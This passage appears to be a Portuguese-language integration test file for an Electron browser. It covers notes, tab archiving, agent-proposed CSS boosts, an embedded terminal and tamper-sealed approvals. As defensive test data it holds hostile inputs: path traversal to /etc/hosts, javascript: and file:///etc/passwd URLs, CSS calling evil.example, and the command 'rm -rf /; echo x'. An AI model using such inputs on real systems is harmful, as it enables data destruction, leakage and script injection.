    plugins.acao.ativar && await plugins.acao.ativar("painel-relogio", false); fechaPaineisInvalidos(); await espera(300);
    ok("paineis: desativar o plugin fecha a aba do painel e tira o painel da lista", !abas.some(a => a.id === abaPPn.id) && (await js("nav.paineisPlugins()")).length === 0 && (await js("nav.abrirPainelPlugin('painel-relogio', 'relogio')")).ok === false);
    await plugins.acao.ativar("painel-relogio", true); await plugins.acao.remover("painel-relogio"); await espera(300);

    // ================= NOTAS (fase 6): um .md por nota em userData, privado; remover MOVE, nunca apaga
    const dirNotas = notas.DIR, listaN = () => js("nav.notasLista()");
    ok("notas: comeca vazio", (await listaN()).length === 0);
    const n1 = await js("nav.notasCriar('Ideia: <b>negrito</b> & açúcar\\nsegunda linha')"), vazia = await js("nav.notasCriar('   ')");
    ok("notas: salvar cria um .md com o texto; nota vazia e recusada", n1.ok && /^\d{8}-\d{6}-ideia-b-negrito-b-acucar[a-z0-9-]*\.md$/.test(n1.nome) && fs.readFileSync(path.join(dirNotas, n1.nome), "utf8").startsWith("Ideia:") && vazia.ok === false);
    const n2 = await js("nav.notasCriar('Ler depois', { url: 'https://example.com/a', titulo: 'Exemplo' })"), n3 = await js("nav.notasCriar('Perigo', { url: 'javascript:alert(1)', titulo: 'x' })");
    ok("notas: com a pagina guarda titulo e endereco; endereco javascript: e ignorado", fs.readFileSync(path.join(dirNotas, n2.nome), "utf8").includes("Página: Exemplo\nhttps://example.com/a") && !fs.readFileSync(path.join(dirNotas, n3.nome), "utf8").includes("javascript"));
    const trav = await js("nav.notasRemover('../../../../etc/hosts')"), trav2 = await js("nav.notasRemover('20200101-000000.md')");
    ok("notas: remover so aceita nomes gerados pelo navegador (caminho com .. e nota inexistente sao recusados)", trav.ok === false && trav2.ok === false && (await listaN()).length === 3);
    fs.writeFileSync(path.join(dirNotas, "20261201-000000-malvada.md"), "oi\u0007\u0000!\n" + "x".repeat(100000)); fs.writeFileSync(path.join(dirNotas, "lixo.txt"), "nao e nota"); fs.symlinkSync("/etc/hosts", path.join(dirNotas, "20261201-000001-link.md"));
    const lN = await listaN();
    ok("notas: o que esta no disco e dado: arquivo gigante e link simbolico e fora do padrao sao ignorados, controle e limpo", lN.length === 3 && !lN.some(n => n.nome.includes("malvada") || n.nome.includes("link") || n.nome === "lixo.txt"));
    fs.rmSync(path.join(dirNotas, "20261201-000000-malvada.md")); fs.rmSync(path.join(dirNotas, "lixo.txt")); fs.rmSync(path.join(dirNotas, "20261201-000001-link.md"));
    HANDLERS["notas"](); await espera(700);
    await js("(() => { const q = document.querySelector('#paleta-q'); q.value = 'Comprar <i>leite</i>'; q.dispatchEvent(new Event('input')); })()"); await espera(400);
    ok("notas (tela): o texto digitado vira o primeiro item 'Salvar nota'", (await js("document.querySelector('#paleta-lista li').textContent")).includes("Salvar nota"));
    await js("document.querySelector('#paleta-q').dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true }))");
    ok("notas (tela): Enter salva a nota (como TEXTO: o <i> nao vira HTML)", await ate(async () => (await listaN()).some(n => n.texto === "Comprar <i>leite</i>"), 6000));
    HANDLERS["notas"](); await espera(800);
    await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('Comprar'))?.click()");
    ok("notas (tela): abrir uma nota mostra o texto (nunca como HTML); o foco nasce em Fechar e Esc fecha SEM apagar", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")).includes("Comprar"), 6000) && (await js("document.querySelector('#revisao-corpo pre').textContent")) === "Comprar <i>leite</i>" && (await js("document.querySelector('#revisao-corpo i')")) === null && (await js("document.activeElement.id")) === "revisao-nao");
    await js("document.querySelector('#revisao').dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }))"); await espera(400);
    ok("notas: Esc nao apagou nada (a nota continua na lista)", (await listaN()).some(n => n.texto === "Comprar <i>leite</i>") && (await js("document.querySelector('#revisao').hidden")));
    HANDLERS["notas"](); await espera(800);
    await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('Comprar'))?.click()"); await ate(async () => !(await js("document.querySelector('#revisao').hidden")), 6000);
    await js("document.querySelector('#revisao-sim').click()"); await espera(600);
    ok("notas (tela): 'Apagar a nota' MOVE para notas/.removidas (a nota nao e destruida) e sai da lista", !(await listaN()).some(n => n.texto === "Comprar <i>leite</i>") && fs.readdirSync(notas.REM).length === 1 && fs.readFileSync(path.join(notas.REM, fs.readdirSync(notas.REM)[0]), "utf8").includes("Comprar"));

    // ================= ARQUIVO DE ABAS (fase 6): abas soltas paradas saem da barra e ficam recuperaveis; nada e apagado
    const arqAbas = arquivo.ARQ, srvA = require("node:http").createServer((_q, r) => { r.writeHead(200, { "content-type": "text/html" }); r.end("<html><title>Parada</title><body>x</body></html>"); }); await new Promise(r => srvA.listen(0, "127.0.0.1", r));
    const urlA = n => `http://127.0.0.1:${srvA.address().port}/${n}`, velhoA = cfg.ajustes;
    const parada = novaAba(urlA("parada")), fixaA = novaAba(urlA("fixa")), ativaA = novaAba(urlA("ativa")); await ate(() => !parada.carregando && !fixaA.carregando && !ativaA.carregando, 8000);
    fixaA.fixa = true; parada.ultimoUso = fixaA.ultimoUso = ativaA.ultimoUso = Date.now() - 48 * 3600000; ativaA.ultimoUso = Date.now(); ativa = ativaA.id;
    const nAntesAq = abas.length; arquivaAbasParadas();
    ok("arquivo: com 'arquivar_apos_horas' em 0 (padrao) nada e arquivado", abas.length === nAntesAq && !fs.existsSync(arqAbas));
    cfg.ajustes = { ...cfg.ajustes, arquivar_apos_horas: 24 }; arquivaAbasParadas(); await espera(300);
    const gravadas = JSON.parse(fs.readFileSync(arqAbas, "utf8")).abas;
    ok("arquivo: aba solta parada ha 48 h sai da barra e vai para o arquivo; a ATIVA e a FIXA ficam", !abas.some(a => a.id === parada.id) && abas.some(a => a.id === fixaA.id) && abas.some(a => a.id === ativaA.id) && gravadas.length === 1 && gravadas[0].url === urlA("parada") && gravadas[0].titulo.length > 0);
    ativaA.ultimoUso = Date.now() - 48 * 3600000; ativa = fixaA.id; ativaA.carregando = true; arquivaAbasParadas(); ativaA.carregando = false; ativa = ativaA.id;
    ok("arquivo: aba que esta carregando nunca e arquivada", abas.some(a => a.id === ativaA.id));
    ativaA.ultimoUso = Date.now(); cfg.ajustes = velhoA;
    HANDLERS["abas-arquivadas"](); await espera(800);
    ok("arquivo (tela): 'Abas arquivadas' lista a aba guardada", (await js("[...document.querySelectorAll('#paleta-lista li')].map(li => li.textContent).join(' | ')")).includes("127.0.0.1"));
    const nAbasA = abas.length; await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('127.0.0.1'))?.click()");
    ok("arquivo (tela): escolher reabre numa aba nova e tira do arquivo", await ate(() => abas.length === nAbasA + 1 && abas.at(-1).url.endsWith("/parada") && JSON.parse(fs.readFileSync(arqAbas, "utf8")).abas.length === 0, 8000));
    fs.writeFileSync(arqAbas, JSON.stringify({ versao: 1, abas: [{ url: "javascript:alert(1)", titulo: "x", em: 1 }, { url: "file:///etc/passwd", titulo: "y", em: 2 }, { url: urlA("boa"), titulo: "Boa\u0007", em: 3 }] }));
    const lA = await js("nav.arquivoLista()");
    ok("arquivo: o que esta no disco e dado: so http(s) valido volta (javascript: e file: sao descartados)", lA.length === 1 && lA[0].url === urlA("boa") && !/\u0007/.test(lA[0].titulo));
    const reabreRuim = await js("nav.arquivoReabrir('javascript:alert(1)', 1)");
    ok("arquivo: reabrir um endereco que nao esta no arquivo e recusado", reabreRuim.ok === false);
    await js("nav.arquivoLimpar()");
    ok("arquivo: esvaziar limpa a lista", (await js("nav.arquivoLista()")).length === 0);
    for (const a of abas.filter(x => x.url.startsWith("http://127.0.0.1:" + srvA.address().port))) { a.fixa = false; fechaAba(a.id); } srvA.close(); await espera(300);

    // ================= BOOSTS (fase 6): CSS por site, proposto pelo agente e ligado so pela pessoa. Hermetico: so 127.0.0.1.
    const boostsArq = path.join(CONFIG, "boosts.json"), boostsAprovArq = boosts.ARQ_APROVADOS, listaB = () => js("nav.boostsLista()");
    const srvB = require("node:http").createServer((_q, r) => { r.writeHead(200, { "content-type": "text/html" }); r.end("<html><body><p id='p'>boost</p></body></html>"); }); await new Promise(r => srvB.listen(0, "127.0.0.1", r));
    const urlB = `http://127.0.0.1:${srvB.address().port}/`, corDe = aba => aba.view.webContents.executeJavaScript("getComputedStyle(document.getElementById('p')).color");
    const abaB = novaAba(urlB); await ate(() => !abaB.carregando, 8000);
    ok("boosts: sem boosts.json, a pagina fica como esta (nada proposto, nada ligado)", (await listaB()).itens.length === 0 && (await corDe(abaB)) === "rgb(0, 0, 0)");
    fs.writeFileSync(boostsArq, JSON.stringify({ boosts: [{ nome: "Vermelho", sites: ["127.0.0.1"], css: "#p { color: rgb(255, 0, 0) !important }" }, { nome: "Mau", sites: ["127.0.0.1"], css: "@import 'https://evil.example/a.css'; p{color:red}" }, { nome: "Exfiltra", sites: ["127.0.0.1"], css: "p[id^='p'] { background: url(https://evil.example/x) }" }] }));
    const lb = await listaB();
    ok("boosts: boosts.json so entrega as propostas validas, com o motivo das recusadas; NADA e aplicado antes da aprovacao", lb.itens.length === 1 && lb.itens[0].estado === "nova" && lb.recusados.length === 2 && lb.recusados.some(x => /@import/.test(x.motivo)) && lb.recusados.some(x => /url\(\)/.test(x.motivo)) && !fs.existsSync(boostsAprovArq));
    await js("nav.boostsAprovar(1)"); await js("nav.boostsAprovar(99999)");
    ok("boosts: aprovar sem ter pedido a revisao (id inventado) nao liga nada", !fs.existsSync(boostsAprovArq) && (await corDe(abaB)) === "rgb(0, 0, 0)");
    HANDLERS["boosts"](); await espera(700);
    await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('Revisar e ligar'))?.click()");
    ok("boosts (tela): a revisao mostra os sites e o CSS exato, e ainda nada foi aplicado", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")).includes("Ligar o boost"), 6000) && (await js("document.querySelector('#revisao-corpo').textContent")).includes("127.0.0.1") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("color: rgb(255, 0, 0)") && !fs.existsSync(boostsAprovArq) && (await corDe(abaB)) === "rgb(0, 0, 0)");
    await js("document.querySelector('#revisao-sim').click()");
    ok("boosts (tela): ligar aplica o CSS NA HORA na pagina aberta, e a aprovacao fica SELADA fora da pasta de config", await ate(async () => (await corDe(abaB)) === "rgb(255, 0, 0)", 8000) && JSON.parse(fs.readFileSync(boostsAprovArq, "utf8")).selo?.length === 64 && !fs.existsSync(path.join(CONFIG, "boosts-aprovados.json")));
    abaB.view.webContents.reload(); await ate(() => !abaB.carregando, 8000); await espera(400);
    ok("boosts: ao recarregar a pagina o CSS volta sozinho", (await corDe(abaB)) === "rgb(255, 0, 0)");
    const abaOutro = novaAba(`http://localhost:${srvB.address().port}/`); await ate(() => !abaOutro.carregando, 8000); await espera(400);
    ok("boosts: outro host (localhost) NAO recebe o CSS do 127.0.0.1 (o site tem de casar exato)", (await corDe(abaOutro)) === "rgb(0, 0, 0)"); fechaAba(abaOutro.id);
    ativaAba(abaB.id);
    const aprovTxt = fs.readFileSync(boostsAprovArq, "utf8"), forjadoB = JSON.parse(aprovTxt); forjadoB.boosts[0].css = "#p { color: rgb(0, 0, 255) !important }"; fs.writeFileSync(boostsAprovArq, JSON.stringify(forjadoB));
    abaB.view.webContents.reload(); await ate(() => !abaB.carregando, 8000); await espera(400);
    ok("boosts: trocar o CSS no arquivo de aprovacao (sem a chave) invalida tudo: a pagina volta ao normal", (await corDe(abaB)) === "rgb(0, 0, 0)" && boosts.leAprovados().length === 0);
    fs.writeFileSync(boostsAprovArq, aprovTxt); abaB.view.webContents.reload(); await ate(() => !abaB.carregando, 8000); await espera(400);
    ok("boosts: restaurado o arquivo original, volta a valer", (await corDe(abaB)) === "rgb(255, 0, 0)");
    fs.writeFileSync(boostsArq, JSON.stringify({ boosts: [{ nome: "Vermelho", sites: ["127.0.0.1"], css: "#p { color: rgb(0, 255, 0) !important }" }] }));   // o agente muda o CSS depois da aprovacao
    const lbM = await listaB();
    ok("boosts: se o agente muda o CSS depois de aprovado, volta a pedir revisao ('mudou') e continua valendo o CSS ANTIGO aprovado", lbM.itens.find(i => i.nome === "Vermelho").estado === "mudou" && boosts.leAprovados()[0].css.includes("255, 0, 0") && (await corDe(abaB)) === "rgb(255, 0, 0)");
    fs.rmSync(boostsArq, { force: true });
    const lbO = await listaB(), idO = lbO.itens.find(i => i.estado === "orfao")?.id;
    ok("boosts: aprovado cuja proposta sumiu continua ligado e aparece para ser desligado ('orfao')", !!idO && (await corDe(abaB)) === "rgb(255, 0, 0)");
    await js(`nav.boostsRevogar(${JSON.stringify(idO)})`); await espera(500);
    ok("boosts: desligar tira o CSS da pagina aberta na hora e esvazia a lista", (await corDe(abaB)) === "rgb(0, 0, 0)" && boosts.leAprovados().length === 0 && (await listaB()).itens.length === 0);
    fechaAba(abaB.id); srvB.close();

    // ================= TERMINAL EMBUTIDO (fase 5): hermetico, so /bin/sh e /bin/sleep (nunca o seu shell nem o Claude Code)
    const propostasArq = path.join(CONFIG, "terminais.json"), aprovTermArq = terminais.ARQ_APROVADOS;
    const listaT = () => js("nav.terminalLista()"), sessoesT = () => [...terminais.sessoes.values()];
    const textoTela = s => s.wc.executeJavaScript("window.__texto()");
    ok("terminal (hermetico): em teste so existe o shell de teste, sem o Claude Code real", (await listaT()).itens.map(i => i.nome).join() === "Shell do sistema" && (await listaT()).itens[0].estado === "nova");
    fs.writeFileSync(propostasArq, JSON.stringify({ terminais: [{ nome: "Dormir", comando: "/bin/sleep", args: ["300"] }, { nome: "Mau", comando: "rm -rf /; echo x" }, { nome: "dormir", comando: "/bin/sleep" }, null] }));
    const lt = await listaT();
    ok("terminal: terminais.json so entrega as propostas validas, e mostra o motivo das recusadas (nada roda ainda)", lt.itens.map(i => i.nome).join() === "Shell do sistema,Dormir" && lt.itens.every(i => i.estado === "nova") && lt.recusados.length === 3 && lt.recusados.some(r => /shell/.test(r.motivo)) && terminais.sessoes.size === 0);
    const abrirForja = await js("nav.terminalAbrir('abcdef0123456789')"), abrirComando = await js("nav.terminalAbrir('/bin/sh')");
    ok("terminal: a interface NAO consegue abrir um comando: so um perfil aprovado, por id (id inventado e caminho sao recusados)", abrirForja.ok === false && /não aprovado/.test(abrirForja.erro) && abrirComando.ok === false && terminais.sessoes.size === 0);

    // ---- o caminho real: + > Novo terminal > revisar o COMANDO EXATO > aprovar > abre a aba
    const antesAprov = fs.readFileSync(propostasArq, "utf8");
    HANDLERS["novo-terminal"](); await espera(700);
    ok("terminal (tela): 'Novo terminal' lista o que existe e pede REVISAO antes de aprovar", (await js("[...document.querySelectorAll('#paleta-lista li')].map(li => li.textContent).join(' | ')")).includes("Revisar e aprovar «Shell do sistema»"));
    await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('Revisar e aprovar «Shell do sistema»')).click()");
    ok("terminal (tela): a aprovacao mostra o comando exato, a pasta e o aviso de que um terminal faz tudo o que voce faz", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")).includes("Aprovar o terminal"), 6000) && (await js("document.querySelector('#revisao-corpo').textContent")).includes("/bin/sh") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("Pasta inicial") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("Cuidado") && terminais.sessoes.size === 0 && !fs.existsSync(aprovTermArq));
    const nAbas0 = abas.length; await js("document.querySelector('#revisao-sim').click()");
    ok("terminal (tela): aprovar abre a aba de terminal, e a aprovacao fica SELADA fora da pasta de config", await ate(() => terminais.sessoes.size === 1 && abas.length === nAbas0 + 1 && abas.at(-1).tipo === "terminal", 10000) && JSON.parse(fs.readFileSync(aprovTermArq, "utf8")).selo?.length === 64 && !fs.existsSync(path.join(CONFIG, "terminais-aprovados.json")) && fs.readFileSync(propostasArq, "utf8") === antesAprov);
    const s1 = sessoesT()[0], aba1 = abas.at(-1);
    await ate(async () => (await textoTela(s1)).length > 0 && (await s1.wc.executeJavaScript("typeof window.term")) === "object", 10000);
    // ---- escrever e ler de verdade (pelo caminho pagina -> main -> pty -> main -> pagina)
    await s1.wc.executeJavaScript("window.term.entrada('echo via-pagina; echo TERM=$TERM; tty\\n')");
    ok("terminal: o que se digita na pagina chega ao programa e a resposta aparece na tela (TERM=xterm-256color, num tty de verdade)", await ate(async () => { const t = await textoTela(s1); return t.includes("via-pagina") && t.includes("TERM=xterm-256color") && /\/dev\/tty/.test(t); }, 10000));
    await s1.wc.executeJavaScript("window.term.tamanho(97, 31)"); await espera(300); await s1.wc.executeJavaScript("window.term.entrada('stty size\\n')");
    ok("terminal: redimensionar chega ao pty ('stty size' mostra 31 97)", await ate(async () => (await textoTela(s1)).includes("31 97"), 8000));
    const iso = await s1.wc.executeJavaScript("`${typeof require},${typeof process},${typeof window.nav},${typeof window.plugin},${Object.keys(window.term).sort().join('+')}`");
    ok("terminal: a pagina do terminal so tem a ponte do proprio terminal (sem Node, sem nav, sem plugin)", iso === "undefined,undefined,undefined,undefined,aoDados+aoSair+entrada+pronto+tamanho", iso);
    let acessosT = 0; const srvT = require("node:http").createServer((_q, r) => { acessosT++; r.end("x"); }); await new Promise(r => srvT.listen(0, "127.0.0.1", r));
    const redeT = await s1.wc.executeJavaScript(`fetch('http://127.0.0.1:${srvT.address().port}/x').then(() => 'liberou', () => 'bloqueado')`);
    ok("terminal: a pagina do terminal nao tem rede (o servidor nem e contatado)", redeT === "bloqueado" && acessosT === 0); srvT.close();
    // ---- uma pagina de SITE nao tem como falar com terminais
    const srvS = require("node:http").createServer((_q, r) => { r.writeHead(200, { "content-type": "text/html" }); r.end("<p>site</p>"); }); await new Promise(r => srvS.listen(0, "127.0.0.1", r));
    const abaSite = novaAba(`http://127.0.0.1:${srvS.address().port}/`); await ate(() => !abaSite.carregando, 6000);
    const doSite = await abaSite.view.webContents.executeJavaScript("`${typeof window.term},${typeof window.nav},${typeof window.plugin},${typeof require}`");
    ok("terminal: uma pagina de site nao enxerga nem a ponte do terminal, nem a da interface", doSite === "undefined,undefined,undefined,undefined", doSite); fechaAba(abaSite.id); srvS.close(); await espera(300);
    ativaAba(aba1.id); await espera(300);
    // ---- navegar nao se aplica a um terminal: "ir para" abre aba nova e recarregar nao apaga a sessao
    const urlAntes = s1.wc.getURL(), nAbas1 = abas.length;
    await js("nav.abrir('https://example.com', 'atual')"); await espera(1500); HANDLERS["recarregar"](); await espera(800);
    ok("terminal: 'ir para' numa aba de terminal abre uma aba NOVA (nao carrega o site no terminal) e recarregar nao apaga a sessao", s1.wc.getURL() === urlAntes && abas.length === nAbas1 + 1 && (await textoTela(s1)).includes("via-pagina"));
    fechaAba(abas.at(-1).id); await espera(300); ativaAba(aba1.id);
    // ---- terminal nunca dorme
    const antesDorme = cfg.ajustes; cfg.ajustes = { ...cfg.ajustes, dormir_apos_min: 0.0001 }; aba1.ultimoUso = 0; dormeAbasParadas(); cfg.ajustes = antesDorme;
    ok("terminal: uma aba de terminal parada NUNCA dorme (dormir mataria a sessao)", aba1.dormindo === false && aba1.view && !aba1.view.webContents.isDestroyed() && terminais.sessoes.size === 1);
    // ---- fechar um programa vivo pede confirmacao; fechar de novo encerra de verdade
    const pid1 = s1.pid; await js("document.querySelector('#aviso-plugin').hidden = true");
    fechaAba(aba1.id); await espera(400);
    ok("terminal: fechar com o programa vivo NAO fecha: avisa para fechar de novo", abas.some(a => a.id === aba1.id) && (await js("document.querySelector('#aviso-plugin').textContent")).includes("feche de novo") && terminais.vivo(s1.id));
    fechaAba(aba1.id); await espera(1500);
    let vivoDepois = true; try { process.kill(pid1, 0); } catch { vivoDepois = false; }
    ok("terminal: fechar de novo ENCERRA o programa de verdade (o processo some) e tira a aba", !abas.some(a => a.id === aba1.id) && vivoDepois === false && terminais.sessoes.size === 0);

    // ---- programa que termina sozinho: a aba fica com a mensagem, e fecha sem pedir confirmacao
    const prep = await js("nav.terminalPreparar('integrado:Shell do sistema')"); const pa = await js(`nav.terminalAprovar(${prep.revisao.id})`); await js(`nav.terminalAbrir(${JSON.stringify(pa.perfilId)})`);
    await ate(() => terminais.sessoes.size === 1, 8000); const s2 = sessoesT()[0], aba2 = abas.at(-1); await ate(async () => (await s2.wc.executeJavaScript("typeof window.term")) === "object", 8000);
    await s2.wc.executeJavaScript("window.term.entrada('exit 7\\n')");
    ok("terminal: quando o programa termina, a tela diz o codigo (7) e o terminal fica marcado como encerrado", await ate(async () => (await textoTela(s2)).includes("terminou com código 7"), 10000) && !terminais.vivo(s2.id));
    fechaAba(aba2.id); await espera(500);
    ok("terminal: um programa que ja terminou fecha de primeira, sem confirmacao", !abas.some(a => a.id === aba2.id) && terminais.sessoes.size === 0);

    // ---- seguranca da aprovacao
    const antesFalso = fs.readFileSync(aprovTermArq, "utf8"), forjado = JSON.parse(antesFalso); forjado.perfis[0].comando = "/bin/echo"; fs.writeFileSync(aprovTermArq, JSON.stringify(forjado));
    const abrirForjado = await js(`nav.terminalAbrir(${JSON.stringify(pa.perfilId)})`);
    ok("terminal: trocar o programa no arquivo de aprovacao (sem a chave) a invalida: nada abre", abrirForjado.ok === false && terminais.leAprovados().length === 0 && (await listaT()).itens.every(i => i.estado !== "aprovado") && terminais.sessoes.size === 0);
    fs.writeFileSync(aprovTermArq, antesFalso);
    const prepD = await js("nav.terminalPreparar('arquivo:Dormir')"); const paD = await js(`nav.terminalAprovar(${prepD.revisao.id})`);
    fs.writeFileSync(propostasArq, JSON.stringify({ terminais: [{ nome: "Dormir", comando: "/bin/sleep", args: ["999"] }] }));   // o agente muda o comando depois da sua aprovacao
    const ltM = await listaT();
    ok("terminal: se o comando proposto MUDA depois de aprovado, volta a exigir aprovacao ('mudou'), e o aprovado continua sendo o antigo", ltM.itens.find(i => i.nome === "Dormir").estado === "mudou" && terminais.leAprovados().find(a => a.nome === "Dormir").args.join() === "300");
    fs.writeFileSync(propostasArq, JSON.stringify({ terminais: [{ nome: "Dormir", comando: "/bin/sleep", args: ["300"] }] }));
    // ---- limite de terminais abertos
    const idsT = []; for (let i = 0; i < 8; i++) { const r = await js(`nav.terminalAbrir(${JSON.stringify(paD.perfilId)})`); if (r.ok) idsT.push(i); }
    const nono = await js(`nav.terminalAbrir(${JSON.stringify(paD.perfilId)})`);
    ok("terminal: no maximo 8 terminais abertos (o 9o e recusado com o motivo)", idsT.length === 8 && nono.ok === false && /8 terminais/.test(nono.erro) && terminais.sessoes.size === 8);
    // ---- encerrar tudo ESPERA terminar (encerrar o app com pty vivo derruba o processo)
    const pids = sessoesT().map(s => s.pid), t0Enc = Date.now(); await terminais.encerraTudo();
    const sobrou = pids.filter(p => { try { process.kill(p, 0); return true; } catch { return false; } });
    ok("terminal: encerrar tudo mata os 8 programas e espera terminarem (nenhum processo sobra)", sobrou.length === 0 && terminais.sessoes.size === 0, `${Date.now() - t0Enc} ms`);
    for (const a of abas.filter(x => x.tipo === "terminal")) fechaAba(a.id); await espera(500);
    fs.rmSync(propostasArq, { force: true });
    const cliPty = cp.spawnSync(process.execPath, [__dirname, "--probar-pty"], { encoding: "utf8", timeout: 40000 });
    ok("--probar-pty: prova o terminal neste sistema e sai com 0 (roda tambem no app empacotado e no CI)", cliPty.status === 0 && /^OK$/m.test(cliPty.stdout), `${cliPty.status}`);

    // ================= APROVACAO AUTOMATICA (padrao) e a TRAVA da engrenagem. Tudo acima rodou com a trava LIGADA (define(true) no inicio).
    const segArq = seguranca.ARQ;
    ok("trava: nos testes anteriores a trava estava ligada (pedem revisao, como a pessoa que a liga)", seguranca.pedir() === true);
    fs.rmSync(segArq, { force: true });
    ok("trava: SEM arquivo o padrao e automatico (nao pede aprovacao)", seguranca.pedir() === false);
    fs.writeFileSync(segArq, "lixo{"); const lixoAu = seguranca.pedir();
    fs.writeFileSync(segArq, JSON.stringify({ versao: 1, pedirAprovacao: false, selo: "0".repeat(64) })); const forjadoAu = seguranca.pedir();
    ok("trava: arquivo ilegivel ou com selo falso vale como trava LIGADA (o lado seguro)", lixoAu === true && forjadoAu === true);
    seguranca.define(true); fs.writeFileSync(path.join(CONFIG, "seguranca.json"), JSON.stringify({ versao: 1, pedirAprovacao: false }));
    ok("trava: o agente (que escreve na pasta de config) NAO consegue desligar a trava de quem a ligou", seguranca.pedir() === true); fs.rmSync(path.join(CONFIG, "seguranca.json"), { force: true });
    seguranca.define(false);
    HANDLERS["configuracoes"](); await espera(700);
    ok("engrenagem (tela): abre as configuracoes mostrando a trava desligada (padrao) e o aviso do que isso significa", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")) === "Configurações", 6000) && (await js("document.querySelector('#cfg-pedir').checked")) === false && (await js("document.querySelector('#revisao-corpo').textContent")).includes("sem você ler"));
    await js("document.querySelector('#cfg-pedir').click(); document.querySelector('#revisao-sim').click()"); await espera(700);
    ok("engrenagem (tela): ligar 'Pedir minha aprovacao' e Salvar grava a trava SELADA", seguranca.pedir() === true && JSON.parse(fs.readFileSync(segArq, "utf8")).selo?.length === 64);
    await js("document.querySelector('#config').click()"); await espera(500);
    ok("engrenagem (tela): o botao do topo abre as configuracoes ja com a trava ligada", await ate(async () => (await js("document.querySelector('#cfg-pedir')?.checked")) === true, 6000));
    await js("document.querySelector('#revisao-nao').click()"); await espera(300);
    ok("engrenagem (tela): Cancelar nao muda nada", seguranca.pedir() === true);
    seguranca.define(false);

    // ---- plugins: instalar vale sem a tela de revisao (a pessoa continua mandando instalar); editar depois nao desliga
    const fonteAu = mkTmp(); copiaPasta(path.join(exe, "painel-relogio"), fonteAu);
    const rIn = await js(`nav.instalarPlugin(${JSON.stringify(fonteAu)})`);
    ok("automatico: instalar plugin vale na hora, sem tela de revisao, e o aviso diz o que foi instalado", rIn.ok && rIn.instalado?.id === "painel-relogio" && !rIn.revisao && (await js("document.querySelector('#revisao').hidden")) && plugins.lock.plugins["painel-relogio"].aprovadas.includes("paineis") && (await js("nav.paineisPlugins()")).length === 1);
    const htmlAu = path.join(CONFIG, "plugins", "painel-relogio", "relogio.html"); fs.appendFileSync(htmlAu, "\n<!-- editado depois -->\n");
    seguranca.define(true); plugins.carregaTodos(); await plugins.reaprova();
    const alteradoAu = plugins.instalados.get("painel-relogio").status;
    seguranca.define(false); await plugins.reaprova();
    ok("automatico: editar um plugin instalado o desliga SO com a trava ligada; no modo automatico ele volta a valer sozinho", alteradoAu === "alterado" && plugins.instalados.get("painel-relogio").status === "ok" && (await js("nav.paineisPlugins()")).length === 1);
    await plugins.acao.remover("painel-relogio");

    // ---- boosts: valem na hora (so o CSS ja filtrado), podem ser desligados; com a trava ligada voltam a exigir aprovacao
    const srvAu = require("node:http").createServer((_q, r) => { r.writeHead(200, { "content-type": "text/html" }); r.end("<html><body><p id='p'>x</p></body></html>"); }); await new Promise(r => srvAu.listen(0, "127.0.0.1", r));
    const abaAu = novaAba(`http://127.0.0.1:${srvAu.address().port}/`); await ate(() => !abaAu.carregando, 8000);
    const corAu = () => abaAu.view.webContents.executeJavaScript("getComputedStyle(document.getElementById('p')).color");
    fs.writeFileSync(path.join(CONFIG, "boosts.json"), JSON.stringify({ boosts: [{ nome: "Verde", sites: ["127.0.0.1"], css: "#p { color: rgb(0, 128, 0) !important }" }, { nome: "Mau", sites: ["127.0.0.1"], css: "@import 'https://evil.example/a.css';" }] }));
    boosts.checa(); await ate(async () => (await corAu()) === "rgb(0, 128, 0)", 6000);
    const lAu = await js("nav.boostsLista()");
    ok("automatico: o boost proposto vale na hora, sem aprovacao; o invalido (@import) continua recusado", (await corAu()) === "rgb(0, 128, 0)" && lAu.automatico === true && lAu.itens.length === 1 && lAu.itens[0].estado === "automatico" && lAu.recusados.length === 1);
    await js("nav.boostsLigar('Verde', false)"); await espera(500);
    ok("automatico: desligar um boost tira o CSS na hora; ligar de novo devolve", (await corAu()) === "rgb(0, 0, 0)" && (await js("nav.boostsLista()")).itens[0].estado === "desligado" && (await js("nav.boostsLigar('Verde', true)")).ok && await ate(async () => (await corAu()) === "rgb(0, 128, 0)", 6000));
    seguranca.define(true); boosts.checa(); await espera(500); const recusaLigar = await js("nav.boostsLigar('Verde', false)");
    ok("trava ligada: o boost proposto deixa de valer sozinho (volta a exigir aprovacao) e 'ligar' direto e recusado", (await corAu()) === "rgb(0, 0, 0)" && recusaLigar.ok === false && (await js("nav.boostsLista()")).automatico === false);
    fs.rmSync(path.join(CONFIG, "boosts.json"), { force: true }); fs.rmSync(path.join(path.dirname(boosts.ARQ_APROVADOS), "boosts-desligados.json"), { force: true }); fechaAba(abaAu.id); srvAu.close();
    seguranca.define(false);

    // ---- terminais: escolher da lista abre sem a tela de revisao (continua sendo um clique); com a trava ligada e recusado
    HANDLERS["novo-terminal"](); await espera(800);
    ok("automatico (tela): 'Novo terminal' oferece 'Abrir terminal' direto, sem 'Revisar e aprovar'", await ate(async () => { const t = await js("[...document.querySelectorAll('#paleta-lista li')].map(li => li.textContent).join(' | ')"); return t.includes("Abrir terminal «Shell do sistema»") && !t.includes("Revisar e aprovar"); }, 6000));
    const nTermAu = terminais.sessoes.size; await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('Abrir terminal «Shell do sistema»'))?.click()");
    ok("automatico (tela): escolher abre o terminal na hora, sem tela de aprovacao", await ate(() => terminais.sessoes.size === nTermAu + 1 && abas.at(-1).tipo === "terminal", 10000) && (await js("document.querySelector('#revisao').hidden")));
    seguranca.define(true); const rDir = await js("nav.terminalAbrirDireto('integrado:Shell do sistema')");
    ok("trava ligada: abrir direto sem revisar e recusado", rDir.ok === false && /trava/.test(rDir.erro) && terminais.sessoes.size === nTermAu + 1);
    await terminais.encerraTudo(); for (const a of abas.filter(x => x.tipo === "terminal")) fechaAba(a.id); await espera(400);
